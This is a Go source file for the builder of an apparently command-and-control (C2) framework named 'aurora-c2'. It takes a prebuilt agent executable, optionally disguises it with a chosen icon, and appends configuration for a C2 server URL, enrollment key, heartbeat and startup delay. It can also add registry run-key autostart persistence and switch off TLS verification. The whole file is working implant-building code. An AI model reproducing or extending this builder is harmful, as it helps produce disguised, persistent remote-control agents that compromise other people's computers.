// Command aurora-builder appends a sealed configuration trailer to a
// prebuilt agent template.
package main

import (
	"crypto/sha256"
	"encoding/hex"
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"strings"

	"aurora-c2/pkg/agentcfg"
	"aurora-c2/pkg/peicon"
)

func main() {
	var (
		template  string
		server    string
		license   string
		out       string
		name      string
		tags      string
		iconPath  string
		persist   bool
		insecure  bool
		delay     int
		heartbeat int
	)
	flag.StringVar(&template, "template", "dist/agent-template.exe", "prebuilt agent executable")
	flag.StringVar(&server, "server", "", "C2 base URL (required)")
	flag.StringVar(&license, "license", "", "enrollment key (required)")
	flag.StringVar(&out, "out", "agent.exe", "output executable")
	flag.StringVar(&name, "name", "agent", "agent display name")
	flag.StringVar(&tags, "tags", "", "comma-separated tags")
	flag.StringVar(&iconPath, "icon", "", "optional .ico file to embed as the executable icon")
	flag.BoolVar(&persist, "persist", false, "install run-key autostart")
	flag.BoolVar(&insecure, "insecure", false, "skip TLS verification (development only)")
	flag.IntVar(&delay, "delay", 0, "startup delay in seconds")
	flag.IntVar(&heartbeat, "heartbeat", 15, "heartbeat interval in seconds")
	flag.Parse()

	if strings.TrimSpace(server) == "" || strings.TrimSpace(license) == "" {
		fmt.Fprintln(os.Stderr, "-server and -license are required")
		os.Exit(2)
	}
	tmpl, err := os.ReadFile(template)
	if err != nil {
		fmt.Fprintln(os.Stderr, "read template:", err)
		os.Exit(1)
	}
	if len(tmpl) < 1024 {
		fmt.Fprintln(os.Stderr, "template is empty or invalid")
		os.Exit(1)
	}
	if strings.TrimSpace(iconPath) != "" {
		icoBytes, err := os.ReadFile(iconPath)
		if err != nil {
			fmt.Fprintln(os.Stderr, "read icon:", err)
			os.Exit(1)
		}
		patched, err := peicon.ApplyICO(tmpl, icoBytes)
		if err != nil {
			fmt.Fprintln(os.Stderr, "apply icon:", err)
			os.Exit(1)
		}
		tmpl = patched
	}
	var tagList []string
	for _, t := range strings.Split(tags, ",") {
		if t = strings.TrimSpace(t); t != "" {
			tagList = append(tagList, t)
		}
	}
	cfg := agentcfg.Config{
		ServerURL:       strings.TrimRight(strings.TrimSpace(server), "/"),
		LicenseKey:      strings.TrimSpace(license),
		Name:            strings.TrimSpace(name),
		Tags:            tagList,
		Persist:         persist,
		StartupDelaySec: delay,
		HeartbeatSec:    heartbeat,
		InsecureTLS:     insecure,
	}
	data, err := agentcfg.Append(tmpl, cfg)
	if err != nil {
		fmt.Fprintln(os.Stderr, "build:", err)
		os.Exit(1)
	}
	if dir := filepath.Dir(out); dir != "." && dir != "" {
		if err := os.MkdirAll(dir, 0o755); err != nil {
			fmt.Fprintln(os.Stderr, "create output dir:", err)
			os.Exit(1)
		}
	}
	if err := os.WriteFile(out, data, 0o755); err != nil {
		fmt.Fprintln(os.Stderr, "write output:", err)
		os.Exit(1)
	}
	sum := sha256.Sum256(data)
	fmt.Printf("built %s (%d bytes)\nsha256 %s\n", out, len(data), hex.EncodeToString(sum[:]))
}
